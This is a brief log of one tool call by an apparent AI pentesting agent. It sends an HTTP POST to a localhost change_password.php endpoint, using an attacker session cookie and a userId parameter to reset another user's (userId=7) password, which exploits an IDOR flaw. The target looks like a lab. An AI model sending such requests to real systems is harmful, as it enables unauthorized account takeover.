# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, oldPassword应为当前session用户(userId=1)的密码Attacker123!而非Test123!","directly_call_identifier":"idor_change_pw_userid7_correct_oldpw","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g","https":"auto","method":"POST","post-params":"oldPassword=Attacker123!\u0026newPassword=AdminPass1!\u0026confirmPassword=AdminPass1!\u0026userId=7","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32855/api/change_password.php"}}
```

